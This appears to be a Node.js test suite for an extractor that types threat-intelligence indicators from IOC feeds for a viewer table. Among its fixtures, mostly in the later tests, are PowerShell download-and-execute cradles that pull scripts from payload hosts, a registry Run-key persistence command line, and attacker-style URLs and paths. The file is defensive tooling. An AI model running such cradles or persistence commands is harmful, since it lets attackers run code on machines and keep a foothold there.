'use strict';

/* Per-feed extraction for the IOC feed viewer.

   The measurement that produced this module: a table built on ioc-classify.js alone
   would have omitted roughly 730 genuine host indicators, because that classifier
   recognises seven atomic types and every one of them is network or file-hash. 348
   filenames, 210 Windows paths, 110 unix paths and 63 registry keys sit in the feeds
   with no way for a reader to know they were dropped.

   So this module is STRICTLY ADDITIVE. It delegates to ioc-classify.js for the seven
   atomic types and adds path, registry and filename on top. That matters because
   ioc-classify.js also governs the public search index and its embargo gate; a second
   implementation of an existing rule would drift silently, whereas adding new types
   on top of a delegated call cannot.

   The agreement test below is the one that pins that property. */

var test = require('node:test');
var assert = require('node:assert');
var X = require('../lib/ioc-table-extract.js');
var C = require('../../../assets/js/ioc-classify.js');

function types(rows) { return rows.map(function (r) { return r.type; }); }
function values(rows) { return rows.map(function (r) { return r.value; }); }

test('atomic types are delegated, not reimplemented', function () {
  var rows = X.extract({ network_indicators: ['185.49.126.140', 'evil.test'],
                         file_hashes: { sha256: ['a'.repeat(64)] } });
  assert.deepEqual(types(rows).sort(), ['domain', 'ipv4', 'sha256']);
});

test('EVERY VALUE ioc-classify CLAIMS IS TYPED IDENTICALLY HERE', function () {
  // The anti-drift property. If this ever fails, the extractor has started
  // second-guessing the shared classifier and the search index will disagree
  // with the table about what an indicator is.
  // Deliberately no public resolver here: those are benign-suppressed by design,
  // so they yield zero rows and would fail this test for the right reason.
  var probes = ['185.49.126.140', 'sub.evil.test', 'https://evil.test/a?b=1',
                'b'.repeat(64), 'c'.repeat(40), 'd'.repeat(32), 'a@b.test',
                'HKLM\\SYSTEM\\Foo', '%TEMP%\\x.exe', '/etc/passwd', 'agent.exe'];
  probes.forEach(function (p) {
    var atomic = C.classify(p);
    if (!atomic) return;               // host-typed or untyped, not this test's business
    var rows = X.extract({ x: [p] });
    assert.equal(rows.length, 1, 'expected one row for ' + p);
    assert.equal(rows[0].type, atomic.type, p + ' typed as ' + rows[0].type);
    assert.equal(rows[0].value, atomic.value, p + ' normalised differently');
  });
});

test('a registry key is typed by its prefix, whatever field it sits in', function () {
  var rows = X.extract({ persistence: [{ service_key: 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Bprotect' },
                                        { key: 'HKCU\\Software\\Foo' }] });
  assert.deepEqual(types(rows), ['registry', 'registry']);
});

test('a Windows path is typed by drive letter, environment variable or UNC', function () {
  var rows = X.extract({ h: ['C:\\Windows\\Temp\\x.exe',
                             '%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\WinDefenderSvc.exe',
                             '\\\\host\\share\\x.dll'] });
  assert.deepEqual(types(rows), ['path', 'path', 'path']);
});

test('a unix path is typed from a known system root only', function () {
  var rows = X.extract({ h: ['/etc/ld.so.preload', '/tmp/.hy2_x', '/nonsense/whatever'] });
  assert.deepEqual(types(rows), ['path', 'path']);
});

test('a bare filename with an executable extension is typed', function () {
  var rows = X.extract({ f: ['agent_xworm.exe', 'payload.dll', 'run.ps1'] });
  assert.deepEqual(types(rows), ['filename', 'filename', 'filename']);
});

test('A SINGLE TOKEN IS NEVER TYPED, because curl and wget live there', function () {
  // 1283 values fall in this shape. boatnet.x86 and main_mpsl are real payload
  // names; curl and wget are commands. Nothing separates them by pattern, so the
  // whole bucket is left to the raw JSON and counted as not typed.
  var rows = X.extract({ Commands: ['curl', 'wget', 'adj_time_year'],
                         Payloads: ['main_mpsl'] });
  assert.deepEqual(rows, []);
});

test('long hex is never typed, so a jarm and a decoded blob are not confused', function () {
  var rows = X.extract({ v: ['2ad2ad0002ad2ad00042d42d00000000f78d2dc0ce6e5bbc5b8149a4872356',
                             '1441591352927326259'] });
  assert.deepEqual(rows, []);
});

test('prose is never typed, however indicator-shaped a sentence looks', function () {
  var rows = X.extract({ n: [{ context: 'Dropped by the loader into the Startup folder',
                               confidence: 'HIGH' }] });
  assert.deepEqual(rows, []);
});

test('values are deduplicated within a feed, keeping the first context', function () {
  var rows = X.extract({ a: [{ value: '1.2.3.4', context: 'C2 server' }],
                         b: [{ value: '1.2.3.4', context: 'later mention' }] });
  assert.equal(rows.length, 1);
  assert.equal(rows[0].context, 'C2 server');
});

test('context is carried when present and null when not', function () {
  var rows = X.extract({ a: [{ value: '5.6.7.8', context: 'staging host' }, '9.9.9.9'] });
  var byVal = {};
  rows.forEach(function (r) { byVal[r.value] = r.context; });
  assert.equal(byVal['5.6.7.8'], 'staging host');
  assert.equal(byVal['9.9.9.9'], null);
});

test('signal-free values are suppressed exactly as the search index suppresses them', function () {
  // 8.8.8.8 and friends are in real feeds. The table must not cry wolf either.
  var rows = X.extract({ n: ['8.8.8.8', '127.0.0.1', '185.49.126.140'] });
  assert.deepEqual(values(rows), ['185.49.126.140']);
});

test('THE NOT-TYPED COUNT IS REPORTED, so an omission cannot look like completeness', function () {
  var r = X.summarise({ Commands: ['curl', 'wget'], n: ['185.49.126.140'] });
  assert.equal(r.rows.length, 1);
  assert.ok(r.untyped >= 2, 'expected the two commands counted as not typed, got ' + r.untyped);
});

test('T-0842 R4-02: a value over the 300-char row cap that WOULD have typed is counted, not vanished', function () {
  // The cap drops the value before any typing, so a long URL used to vanish
  // with no row and no not-typed count while the search index (which has no
  // cap) kept it: two public surfaces disagreeing about whether the value
  // exists. Counted only when it would have been a row (it classifies or is
  // host-shaped), so the page's honesty number still excludes prose.
  var longUrl = 'https://evilc2operator.example/' + 'a'.repeat(290);
  assert.ok(longUrl.length > 300, 'fixture must be over the cap');
  var r = X.summarise({ n: [longUrl] });
  assert.equal(r.rows.length, 0);
  assert.ok(r.untyped >= 1, 'expected the over-cap URL counted as not typed, got ' + r.untyped);
});

test('T-0842 R4-02 control: over-cap PROSE is still not counted, the page number must not inflate', function () {
  // The corpus's 212 over-cap strings are all prose descriptions. Counting
  // them would inflate the not-typed number the page prints with text that
  // never wanted to be an indicator.
  var prose = 'This entry documents the operator\'s own triage of the campaign and ' +
    'explains at length why no individual value below is separately blockable, ' +
    'because every address in this bucket belongs to a shared hosting range ' +
    'used by unrelated tenants for ordinary business sites, and because the ' +
    'hosting provider in question has already been notified through the ' +
    'standard abuse channel with no response within the disclosure window.';
  assert.ok(prose.length > 300, 'fixture must be over the cap');
  var r = X.summarise({ notes: [prose] });
  assert.equal(r.rows.length, 0);
  assert.equal(r.untyped, 0);
});

test('T-0842 R4-04: benign-suppressed values are counted, not silently dropped', function () {
  // The index side prints its suppressed count; the tables side dropped the
  // value with no row and no counter anywhere. A feed that starts publishing
  // 8.8.8.8 in an indicator bucket must be visible in the pipeline's output.
  var r = X.summarise({ n: ['8.8.8.8', '185.49.126.140'] });
  assert.equal(r.rows.length, 1);
  assert.equal(r.suppressed, 1, 'expected the benign value counted as suppressed');
});

test('T-0842 R4-04 control: the never-block walk suppresses nothing, so it counts nothing', function () {
  // github.com inside hunt_only_never_block is there to be shown, not
  // filtered; the suppression count belongs to the ordinary walk alone.
  var r = X.summarise({ hunt_only_never_block: [{ value: 'github.com',
                                                  context: 'Shared platform, do not block' }] });
  assert.equal(r.suppressed, 0);
  assert.equal(r.neverBlockRows.length, 1);
});

test('an empty feed yields no rows and says nothing was typed', function () {
  var r = X.summarise({});
  assert.deepEqual(r.rows, []);
  assert.equal(r.untyped, 0);
});

test('rows sort by type then value, so a page diff is stable across runs', function () {
  var a = X.extract({ n: ['evil.test', '1.2.3.4', 'aaa.test'] });
  var b = X.extract({ n: ['aaa.test', 'evil.test', '1.2.3.4'] });
  assert.deepEqual(a, b);
});

/* --- the never-block bucket: 2026-09-13, closing the leak -------------------

   hunt_only_never_block is real intelligence that must never enter the
   ordinary, exportable row set. The three shapes below are all present in the
   live corpus (see returns/measure-leak.md and returns/surface-fix-plan.md
   from this run): the common reduced object, a group-level note with values
   nested in a sub-array and no `value` field on the object itself (the
   seasia-gov-exploitation-toolkit shape, and the one carrying api.telegram.org
   in production), and a value that also sits in an ordinary bucket, which the
   dedupe rule below must resolve toward safety. */

test('a never-block value is excluded from the ordinary rows entirely', function () {
  var r = X.summarise({ network_indicators: { domains: ['evil.test'] },
                        hunt_only_never_block: [{ value: 'api.telegram.org',
                                                  category: 'messaging platform',
                                                  context: 'Shared platform, do not block' }] });
  assert.deepEqual(values(r.rows), ['evil.test']);
  assert.deepEqual(values(r.neverBlockRows), ['api.telegram.org']);
});

test('a never-block value nested in a sub-array with no value field on its own object is still found', function () {
  // The seasia-gov-exploitation-toolkit shape: a group note plus a bare array
  // of domains, none of which carry their own { value } wrapper.
  var r = X.summarise({
    hunt_only_never_block: [{
      note: 'Shared public infrastructure, never block or ship as campaign IOCs',
      domains: ['gsocket.io', 'api.telegram.org', 'discord.com']
    }]
  });
  assert.deepEqual(values(r.rows), []);
  assert.deepEqual(values(r.neverBlockRows).sort(),
    ['api.telegram.org', 'discord.com', 'gsocket.io']);
  r.neverBlockRows.forEach(function (row) {
    assert.match(row.context, /never block/i);
  });
});

test('a value in BOTH an ordinary bucket and the never-block bucket resolves toward safety', function () {
  var r = X.summarise({
    network_indicators: { ipv4: ['172.237.149.231'] },
    hunt_only_never_block: [{ value: '172.237.149.231', category: 'shared TDS landing' }]
  });
  assert.deepEqual(values(r.rows), [], 'the ordinary row must be dropped, not duplicated');
  assert.deepEqual(values(r.neverBlockRows), ['172.237.149.231']);
});

test('the never-block reason preference order matches the approved list, false_positive_risk first', function () {
  var r = X.summarise({ hunt_only_never_block: [{
    value: '1.2.3.4', context: 'a weaker label', purpose: 'a middling label',
    false_positive_risk: 'the strongest label, chosen over the others'
  }] });
  assert.equal(r.neverBlockRows[0].context, 'the strongest label, chosen over the others');
});

test('a never-block reason is not truncated at the 90-char cap the ordinary role label uses', function () {
  var long = 'This reason is deliberately written to run past ninety characters so the ' +
    'cap that applies to an ordinary indicator label does not apply here.';
  assert.ok(long.length > 90);
  var r = X.summarise({ hunt_only_never_block: [{ value: '1.2.3.4', context: long }] });
  assert.equal(r.neverBlockRows[0].context, long);
});

test('a never-block value with no reason in any preferred field renders the explicit gap string', function () {
  var r = X.summarise({ hunt_only_never_block: [{ value: '1.2.3.4', category: 'author-marked never-block' }] });
  assert.equal(r.neverBlockRows[0].context, 'No reason recorded in the feed');
});

test('the benign-value filter does not apply inside the never-block walk', function () {
  // github.com is in BENIGN_DOMAINS and would be suppressed entirely from the
  // ordinary walk. Inside hunt_only_never_block it must still render, with
  // its recorded reason, because the whole point of this section is to show
  // it, not filter it a second time through an unrelated mechanism.
  var r = X.summarise({ hunt_only_never_block: [{ value: 'github.com', category: 'vendor download' }] });
  assert.deepEqual(values(r.neverBlockRows), ['github.com']);
});

/* --- reason-keyed entries and host:port survival: 2026-09-22 ---------------

   gotenberg-rce-cryptomining-107-175-69-137 is the only feed in the corpus
   whose hunt_only_never_block entries justify themselves under `reason`
   rather than any of the other NB_ROLE_KEYS, and it is also the only feed
   carrying host:port values (two mining-pool endpoints) in that bucket. Both
   defects shipped together and are fixed together; these cases are the
   feed's own shape, not an invented fixture. */

test('a never-block entry justified under `reason` renders that text, not the fallback', function () {
  var r = X.summarise({ hunt_only_never_block: [{
    value: 'vibecoders.vip', category: 'shared cryptojacking-kit drop layer',
    reason: 'Carries this campaign\'s exact miner hash, but the serving install ' +
      'family has multiple independent unrelated submitters.'
  }] });
  assert.equal(r.neverBlockRows[0].context,
    'Carries this campaign\'s exact miner hash, but the serving install family ' +
    'has multiple independent unrelated submitters.');
});

test('a never-block host:port value survives into the table as type endpoint', function () {
  var r = X.summarise({ hunt_only_never_block: [{
    value: 'gulf.moneroocean.stream:10032', category: 'shared mining-pool infrastructure',
    reason: 'MoneroOcean is a public mining pool used by unrelated operators.'
  }] });
  assert.equal(r.neverBlockRows.length, 1);
  assert.equal(r.neverBlockRows[0].type, 'endpoint');
  assert.equal(r.neverBlockRows[0].value, 'gulf.moneroocean.stream:10032');
  assert.equal(r.neverBlockRows[0].context,
    'MoneroOcean is a public mining pool used by unrelated operators.');
});

test('the fallback still fires for a genuinely empty never-block entry, reason included', function () {
  // `category` is corpus-real (every gotenberg never-block object carries one)
  // and deliberately absent from NB_ROLE_KEYS: it is a short label, not a
  // justification, and must never be picked up as one.
  var r = X.summarise({ hunt_only_never_block: [{
    value: '203.0.113.50', category: 'shared mining-pool infrastructure'
  }] });
  assert.equal(r.neverBlockRows[0].context, 'No reason recorded in the feed');
});

test('a feed with no hunt_only_never_block bucket yields an empty neverBlockRows, not an error', function () {
  var r = X.summarise({ network_indicators: ['1.2.3.4'] });
  assert.deepEqual(r.neverBlockRows, []);
});

test('a bare BLOCK caveat rating is excluded from the ordinary context', function () {
  // Pins the boundary the next two tests exist to widen: a rating with nothing else is
  // still correctly dropped, so the directive check below narrows the filter without
  // reopening the over-inclusion defect it was built to close.
  var r = X.summarise({ network_indicators: { ipv4: [
    { value: '198.51.100.1', action: 'BLOCK', false_positive_risk: 'low' }
  ] } });
  assert.equal(r.rows[0].context, null);
});

test('a rating-prefixed GENUINE caveat survives, and is not mistaken for a bare rating', function () {
  // 2026-09-17 second independent review: a rating-word PREFIX match alone would have
  // silently dropped a real defender warning that happens to open with a rating word.
  // Both fixtures are the reviewer's own constructed examples, reproduced verbatim.
  var r1 = X.summarise({ network_indicators: { ipv4: [{
    value: '203.0.113.10', action: 'BLOCK',
    notes: 'LOW confidence this is a shared victim VPS; notify victim before blocking'
  }] } });
  assert.equal(r1.rows[0].context,
    'LOW confidence this is a shared victim VPS; notify victim before blocking');

  var r2 = X.summarise({ network_indicators: { domains: [{
    value: 'example-shared-host.test', action: 'BLOCK',
    false_positive_risk: 'HIGH, shared hosting, notify the owner before blocking'
  }] } });
  assert.equal(r2.rows[0].context, 'HIGH, shared hosting, notify the owner before blocking');
});

test('a rating-prefixed GENUINE caveat survives even with NO directive word on the list', function () {
  // 2026-09-18 third independent review: the directive-word list itself is the failure mode
  // CLAUDE.md names ("a check built from an enumeration finds what is on the enumeration and
  // reports clean on everything else"). Both fixtures are the reviewer's own constructed
  // examples from that round, reproduced verbatim: neither contains a word from DIRECTIVE_RX.
  var r1 = X.summarise({ network_indicators: { ipv4: [{
    value: '203.0.113.11', action: 'BLOCK',
    notes: 'LOW confidence this is a shared victim VPS; operator owns the host'
  }] } });
  assert.equal(r1.rows[0].context,
    'LOW confidence this is a shared victim VPS; operator owns the host');

  var r2 = X.summarise({ network_indicators: { domains: [{
    value: 'example2.test', action: 'BLOCK',
    false_positive_risk: 'HIGH, shared hosting, escalate to the abuse desk first'
  }] } });
  assert.equal(r2.rows[0].context, 'HIGH, shared hosting, escalate to the abuse desk first');
});

test('all 24 real corpus rating-only shapes stay excluded under the inverted (fail-toward-carrying) rule', function () {
  // The corpus has exactly two shapes beyond a bare word: a single wrapping parenthetical and a
  // single leading comma with one plain fragment. Both are named boundary cases for
  // isRatingOnly(), not incidental examples.
  var bareLow = X.summarise({ network_indicators: { ipv4: [{
    value: '198.51.100.2', action: 'BLOCK', false_positive_risk: 'low'
  }] } });
  assert.equal(bareLow.rows[0].context, null);

  var bareNone = X.summarise({ network_indicators: { ipv4: [{
    value: '198.51.100.3', action: 'BLOCK', false_positive_risk: 'NONE'
  }] } });
  assert.equal(bareNone.rows[0].context, null);

  var parenQualifier = X.summarise({ network_indicators: { domains: [{
    value: 'd1.test', action: 'BLOCK',
    false_positive_risk: 'LOW (specific operator-controlled domain)'
  }] } });
  assert.equal(parenQualifier.rows[0].context, null);

  var commaQualifier = X.summarise({ network_indicators: { ipv4: [{
    value: '198.51.100.4', action: 'BLOCK',
    false_positive_risk: 'NONE, confirmed operator-owned infrastructure'
  }] } });
  assert.equal(commaQualifier.rows[0].context, null);
});

test('a descriptive, directive-free genuine caveat with no rating prefix at all is carried', function () {
  var r = X.summarise({ network_indicators: { ipv4: [{
    value: '198.51.100.5', action: 'BLOCK',
    notes: 'Underlying host is a hospital patient portal; the vendor asked us to hold before any takedown'
  }] } });
  assert.equal(r.rows[0].context,
    'Underlying host is a hospital patient portal; the vendor asked us to hold before any takedown');
});

test('FAIL-DIRECTION: a value isRatingOnly() cannot classify is carried, never dropped', function () {
  // Pins the design intent directly, not just its consequences: the function is a positive
  // test for rating-ONLY, and anything it does not recognise falls through to "not rating-only"
  // rather than "assume rating and drop". This fixture has a rating-word prefix but an
  // unrecognised separator (a colon) and a second comma, so it fits none of the three shapes.
  var r = X.summarise({ network_indicators: { ipv4: [{
    value: '198.51.100.6', action: 'BLOCK',
    false_positive_risk: 'LOW: shared with three other tenants, treat with care'
  }] } });
  assert.equal(r.rows[0].context, 'LOW: shared with three other tenants, treat with care');
});

/* --- per-row analyst fields: 2026-10-09 -------------------------------------

   confidence, action and false_positive_risk (carried as fp_risk) are read from
   the SAME object the value sits in, normalised, and otherwise null. They are
   display metadata for the viewer's optional columns: nothing about which rows
   exist, their order, the never-block split or the untyped count may change. */

test('confidence, action and fp_risk are carried from the indicator object, normalised', function () {
  var rows = X.extract({ network_indicators: { ips: [{
    value: '203.0.113.7', confidence: ' high ', action: 'block', false_positive_risk: 'LOW'
  }] } });
  assert.equal(rows.length, 1);
  assert.equal(rows[0].confidence, 'HIGH', 'confidence is trimmed and upper-cased');
  assert.equal(rows[0].action, 'BLOCK', 'a single-word action is trimmed and upper-cased');
  assert.equal(rows[0].fp_risk, 'low', 'fp_risk is trimmed and lower-cased');
});

test('a row whose object records none of the three fields carries null for each', function () {
  var rows = X.extract({ a: [{ value: '203.0.113.8', context: 'staging' }, '203.0.113.9'] });
  rows.forEach(function (r) {
    assert.strictEqual(r.confidence, null, r.value + ' confidence');
    assert.strictEqual(r.action, null, r.value + ' action');
    assert.strictEqual(r.fp_risk, null, r.value + ' fp_risk');
  });
});

test('a non-string field value is null, never stringified', function () {
  // false_positive_risk: true is corpus-real (nine objects across six feeds).
  var rows = X.extract({ a: [{ value: '203.0.113.10', confidence: 3, action: ['BLOCK'],
                               false_positive_risk: true }] });
  assert.strictEqual(rows[0].confidence, null);
  assert.strictEqual(rows[0].action, null);
  assert.strictEqual(rows[0].fp_risk, null);
});

test('a blank or whitespace-only field is null, so no empty badge is rendered', function () {
  var rows = X.extract({ a: [{ value: '203.0.113.11', confidence: '  ', action: '' }] });
  assert.strictEqual(rows[0].confidence, null);
  assert.strictEqual(rows[0].action, null);
});

test('the fields come from the NEAREST object: a feed-level confidence is not inherited', function () {
  // metadata.confidence rates the whole feed. The row's own object says nothing,
  // so the row says nothing; inheriting would print HIGH on every row of a feed.
  var rows = X.extract({ metadata: { confidence: 'HIGH', action: 'BLOCK' },
                         network_indicators: { ips: [{ value: '203.0.113.12', context: 'C2' }] } });
  assert.strictEqual(rows[0].confidence, null);
  assert.strictEqual(rows[0].action, null);
});

test('a value in a nested sub-object does not inherit the parent indicator object\'s fields', function () {
  var rows = X.extract({ a: [{ value: '203.0.113.13', confidence: 'DEFINITE',
                               related: { value: 'evil.test' } }] });
  var byVal = {};
  rows.forEach(function (r) { byVal[r.value] = r; });
  assert.equal(byVal['203.0.113.13'].confidence, 'DEFINITE');
  assert.strictEqual(byVal['evil.test'].confidence, null);
});

test('a bare array of values under an object takes that object\'s fields, through the array', function () {
  // The seasia shape: a group object with a note and a plain list of domains.
  var rows = X.extract({ a: [{ note: 'group', confidence: 'MODERATE', domains: ['a.test', 'b.test'] }] });
  assert.deepEqual(rows.map(function (r) { return r.confidence; }), ['MODERATE', 'MODERATE']);
});

test('on a duplicated value the first object\'s fields win, exactly as its context does', function () {
  var rows = X.extract({ a: [{ value: '203.0.113.14', confidence: 'HIGH', action: 'BLOCK' }],
                         b: [{ value: '203.0.113.14', confidence: 'LOW', action: 'MONITOR' }] });
  assert.equal(rows.length, 1);
  assert.equal(rows[0].confidence, 'HIGH');
  assert.equal(rows[0].action, 'BLOCK');
});

test('the fields change nothing about which rows exist, their order, the split or the untyped count', function () {
  var plain = {
    network_indicators: { ipv4: ['203.0.113.15', { value: 'evil.test' }] },
    Commands: ['curl', 'wget'],
    hunt_only_never_block: [{ value: 'api.telegram.org', context: 'Shared platform' }]
  };
  var tagged = {
    network_indicators: { ipv4: [{ value: '203.0.113.15', confidence: 'HIGH', action: 'BLOCK',
                                   false_positive_risk: 'low' },
                                 { value: 'evil.test', confidence: 'LOW', action: 'HUNT' }] },
    Commands: ['curl', 'wget'],
    hunt_only_never_block: [{ value: 'api.telegram.org', context: 'Shared platform',
                              confidence: 'HIGH', action: 'BLOCK' }]
  };
  var a = X.summarise(plain), b = X.summarise(tagged);
  assert.deepEqual(values(a.rows), values(b.rows));
  assert.deepEqual(types(a.rows), types(b.rows));
  assert.equal(a.untyped, b.untyped);
  assert.deepEqual(a.neverBlockRows, b.neverBlockRows,
    'never-block rows carry type, value and context only, whatever the object recorded');
});

test('the never-block rows carry no analyst fields at all', function () {
  var r = X.summarise({ hunt_only_never_block: [{ value: 'api.telegram.org', context: 'Shared',
                                                   confidence: 'HIGH', action: 'BLOCK',
                                                   false_positive_risk: 'high' }] });
  assert.deepEqual(Object.keys(r.neverBlockRows[0]).sort(), ['context', 'type', 'value']);
});

/* Two values the columns deliberately do NOT carry (2026-10-09, found on the
   real corpus the first time the columns rendered). */
test('an action that is a path or command is null, not a badge', function () {
  var r = X.summarise({ host_indicators: { registry: [
    { value: 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree\\RuntimeBroker',
      type: 'registry', action: '%APPDATA%\\SUBDIR\\CLIENT.EXE' },
    { value: 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', type: 'registry', action: 'block (after validation)' }
  ] } });
  var byVal = {};
  r.rows.forEach(function (row) { byVal[row.value] = row; });
  assert.equal(byVal['HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree\\RuntimeBroker'].action, null);
  /* Multi-word: the feed's own case is kept (D8), so this reads as authored. */
  assert.equal(byVal['HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'].action, 'block (after validation)');
});

test('D8: a multi-word action keeps the feed\'s own case, a single word is upper-cased', function () {
  var rows = X.extract({ network_indicators: { ipv4: [
    { value: '203.0.113.30', action: 'Sweep endpoints for .claude/settings.local.json' },
    { value: '203.0.113.31', action: 'Monitor for `WebFetch(domain:docs.openclaw.ai)` in allowlists' },
    { value: '203.0.113.32', action: 'monitor' },
    { value: '203.0.113.33', action: 'Block at perimeter; monitor inbound from non-developer hosts' }
  ] } });
  var byVal = {};
  rows.forEach(function (r) { byVal[r.value] = r; });
  /* Case is part of the text a defender reads: a hunt string inside an action
     changed meaning when it was upper-cased (round-2 review, action case). */
  assert.equal(byVal['203.0.113.30'].action, 'Sweep endpoints for .claude/settings.local.json');
  assert.equal(byVal['203.0.113.31'].action,
    'Monitor for `WebFetch(domain:docs.openclaw.ai)` in allowlists');
  assert.equal(byVal['203.0.113.32'].action, 'MONITOR');
  assert.equal(byVal['203.0.113.33'].action,
    'Block at perimeter; monitor inbound from non-developer hosts');
});

test('a one-word FP risk is lower-cased, a sentence is kept as authored', function () {
  var r = X.summarise({ network_indicators: { domains: [
    { value: 'one.example', type: 'domain', false_positive_risk: 'Low' },
    { value: 'two.example', type: 'domain', false_positive_risk: 'Medium: Qihoo 360 also resolves this name.' }
  ] } });
  var byVal = {};
  r.rows.forEach(function (row) { byVal[row.value] = row; });
  assert.equal(byVal['one.example'].fp_risk, 'low');
  assert.equal(byVal['two.example'].fp_risk, 'Medium: Qihoo 360 also resolves this name.');
});

/* T-1071: the not-typed counter's shape rule for the 121-300 char band. */
function untypedOf(v) {
  return X.summarise({ n: [v] }).untyped;
}

test('T-1071: a 150-char space-free token or a 150-char path leaves the band counted as not typed', function () {
  var token = 'Zm9v' + 'QmFy'.repeat(36) + '=='.slice(0, 2);
  assert.ok(token.length > 120 && token.length <= 300 && token.indexOf(' ') === -1);
  assert.equal(C.classify(token), null);
  assert.equal(untypedOf(token), 1);
  var p = '~/' + 'seg/'.repeat(37) + 'x';   // a path no path rule types: it falls to the not-typed count
  assert.ok(p.length > 120 && p.length <= 300);
  assert.equal(untypedOf(p), 1);
  var urls = 'http://1.2.3.4/a.php?x=1; http://5.6.7.8/files/setup2.exe; http://9.9.9.9/b.php?pub=abcdefghij; http://3.3.3.3/zzzzzzzzzzzz';
  assert.ok(urls.length > 120, 'fixture must sit in the band, got ' + urls.length);
  assert.equal(untypedOf(urls), 1);
});

test('T-1071 control: a 150-char sentence containing a slash is prose and does not count', function () {
  var s = 'Monitor the /health endpoint and alert on repeated requests from a single source; compare the response against the baseline for this service version and host.';
  assert.ok(s.length > 120 && s.length <= 300 && /\//.test(s));
  assert.equal(untypedOf(s), 0);
  var starts = '/health returns a JSON body whose field combination is common in many frameworks and should be treated as a weak signal only, never as an indicator by itself.';
  assert.ok(starts.length > 120);
  assert.equal(untypedOf(starts), 0);
  assert.equal(X.bandShaped('C:\\Program Files\\Some Vendor\\Tool Suite\\app.exe and then it runs the installer quietly in the background'), false);
});

test('T-1071: the band stays capped at 300 and the 120 rule is unchanged', function () {
  assert.equal(untypedOf('a'.repeat(301)), 0);
  assert.equal(untypedOf('a'.repeat(120)), 1);
  assert.equal(untypedOf('Monitor for this /x thing in the logs'), 1);   // <=120 slash rule, unchanged
});

/* T-1071 review r1 (F1): three indicator shapes that begin with neither a path root nor a scheme. */
test('T-1071 r1: a user-agent string in the 121-300 band counts as not typed', function () {
  var ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0 OPR/105.0.0.0';
  assert.ok(ua.length > 120 && ua.length <= 300);
  assert.equal(untypedOf(ua), 1);
  var curl = 'curl/8.4.0 (x86_64-pc-linux-gnu) libcurl/8.4.0 OpenSSL/3.0.11 zlib/1.2.13 brotli/1.0.9 zstd/1.5.5 libidn2/2.3.4 libpsl/0.21.2 nghttp2/1.57.0';
  assert.ok(curl.length > 120);
  assert.equal(untypedOf(curl), 1);
});

test('T-1071 r1: an executable-led command line in the 121-300 band counts as not typed', function () {
  var cmd = 'cmd.exe /k %windir%\\System32\\reg.exe ADD HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d C:\\Users\\Public\\u.exe /f';
  assert.ok(cmd.length > 120 && cmd.length <= 300);
  assert.equal(untypedOf(cmd), 1);
});

test('T-1071 r1: an HTTP-verb-led URI pattern in the 121-300 band counts as not typed', function () {
  var uri = 'POST /{script|scripts|bundles|javascripts}(/[a-z0-9_-]+)*/[a-zA-Z0-9]{6,12}\\.(js|woff|php)\\?(id|sid|token)=[A-Za-z0-9+/=]{20,64}&t=[0-9]{10,13}';
  assert.ok(uri.length > 120 && uri.length <= 300);
  assert.equal(untypedOf(uri), 1);
});

test('T-1071 r1 control: prose that merely contains "POST /" or ".exe " mid-sentence still counts 0', function () {
  var a = 'Alert when a client sends POST /upload with a body larger than the baseline for this service and the source address has no earlier history in the logs.';
  var b = 'Hunt for the dropper by looking for setup.exe followed by a child process that was not seen in the baseline for this host class over the previous thirty days.';
  [a, b].forEach(function (s) {
    assert.ok(s.length > 120 && s.length <= 300);
    assert.equal(untypedOf(s), 0);
  });
  assert.equal(X.bandShaped(a), false);
  assert.equal(X.bandShaped(b), false);
});

/* T-1190: a .NET-type-accessor-led script line with a URL or download call counts in the band. */
test('T-1190: a PowerShell download-cradle line starting with a .NET type accessor counts as not typed (the russian-gemini 236-char line)', function () {
  var ps = "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; $h = @{'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}; iex (Invoke-RestMethod -Uri 'https://payloads.tralalarkefe.com/run_bg.ps1' -Headers $h)";
  assert.equal(ps.length, 236);
  assert.equal(untypedOf(ps), 1);
  var wc = "[System.Net.WebClient]::new().DownloadString('hxxp://stage.example.invalid/a/b/c/loader.ps1') | IEX; $u = 'x'; [Net.ServicePointManager]::Expect100Continue = $false; Start-Sleep 5";
  assert.ok(wc.length > 120 && wc.length <= 300);
  assert.equal(untypedOf(wc), 1);
});

test('T-1190 control: prose mentioning [System.Net] mid-sentence, or a bare accessor setting with no URL or call, counts 0', function () {
  var a = 'Look for scripts that set [System.Net]::ServicePointManager options and then fetch a remote file from the internet using a web request in the same script block on a host.';
  assert.ok(a.length > 120 && a.length <= 300);
  assert.equal(untypedOf(a), 0);
  var b = '[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12 and then the rest of this note is about hardening guidance for admins of the estate.';
  assert.ok(b.length > 120 && b.length <= 300);
  assert.equal(untypedOf(b), 0);
  /* T-1190 review r1 (Axis 2, 1): the accessor must START the line. This one carries the
     accessor and a download call and is script-shaped, but opens on a variable, so only
     the anchor keeps it out; dropping the `^` turns this assertion red. */
  var c = "$p = 3072; [Net.ServicePointManager]::SecurityProtocol = $p; iex (Invoke-RestMethod -Uri 'hxxps://stage.example.invalid/a/run_bg.ps1' -Headers @{'X' = '1'}); Start-Sleep 5";
  assert.ok(c.length > 120 && c.length <= 300);
  assert.equal(untypedOf(c), 0);
});
